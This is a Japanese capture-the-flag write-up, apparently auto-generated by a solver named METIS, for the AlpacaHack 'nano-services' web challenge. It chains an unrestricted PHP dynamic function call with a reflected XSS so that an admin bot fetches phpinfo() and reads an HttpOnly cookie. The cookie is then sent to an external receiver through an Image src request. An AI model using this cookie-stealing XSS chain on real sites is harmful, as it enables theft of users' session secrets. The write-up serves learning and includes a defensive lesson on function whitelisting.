# Nano Services

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily |
| 問題番号 | nano-services |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-11-24 12:37 JST） |
| Flag | `⟦answer:alpacahack-daily/nano-services.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | xss, php, phpinfo, httponly, admin-bot |
| 問題URL | https://alpacahack.com/daily/challenges/nano-services |
| METIS run | `787c1f25b3904e2087eb684173f5ea20` |

## 概要

PHP の func パラメータで任意の引数なし関数を呼べる。echoString の反射型 XSS で bot 上にスクリプトを実行し、同一オリジンで func=phpinfo を fetch して HTTP_COOKIE から HttpOnly の FLAG を読み出し、外部 receiver に送る。

## 解析

function_exists($func) だけで $func() を呼ぶため、定義済みの 3 関数以外に phpinfo など組み込み関数も呼べる。echoString は未エスケープで反射 XSS。HttpOnly cookie は document.cookie から読めないが、phpinfo() の出力 (HTTP_COOKIE) にリクエストの Cookie が含まれるため、XSS から fetch して読める。

## 解法

bot の /api/report に path=?func=echoString&string=<script>...</script> を渡す。script は fetch('/?func=phpinfo') の本文から /FLAG=[^<\s]*/ を抽出し new Image().src=RECEIVER+'?f='+encodeURIComponent(...) で送信する。

## 使用したスクリプト

- [nano-services-solver.py](files/nano-service/nano-services-solver.py)

## 学び・再利用できる手法

- 動的関数呼び出しは組み込み関数 (phpinfo) も呼べる
- HttpOnly cookie はサーバ側が反射する出力 (phpinfo 等) 経由で読める

- **XSS から phpinfo を fetch して HttpOnly cookie を回収**（web）: 同一オリジンの phpinfo() 出力は HTTP_COOKIE を含むため、HttpOnly でも XSS から fetch して読める。
  - 適用条件: 任意の引数なし関数を呼べる、または phpinfo/環境表示ページに到達できる。XSS が bot 上で動く
- **未制限の動的関数呼び出し (function_exists + $func())**（web）: function_exists による許可は組み込み関数も通すため、ホワイトリストが必要。
  - 適用条件: ユーザ入力が関数名として呼ばれる

## METISの記録

- 期間: 2026-11-24 11:59 JST 〜 2026-11-24 12:37 JST
- 使用アクション数: 4（official_flag_submission_browser ×1, read_only_artifact_analysis ×3）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-11-24 12:37 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 391,092 | `bb0937ca512f1949e13d2ddfd54dc3a7488596c30de87fa35b08487e8665664c` |
| 01-00-nano-services.tar.gz | 22,997 | `ab14d928e3f977847c3068d671176cff7a10156dcc59d47e0e48b97f9a2663f7` |

<sub>METIS writeup — 更新: 2026-11-24 12:37 JST</sub>
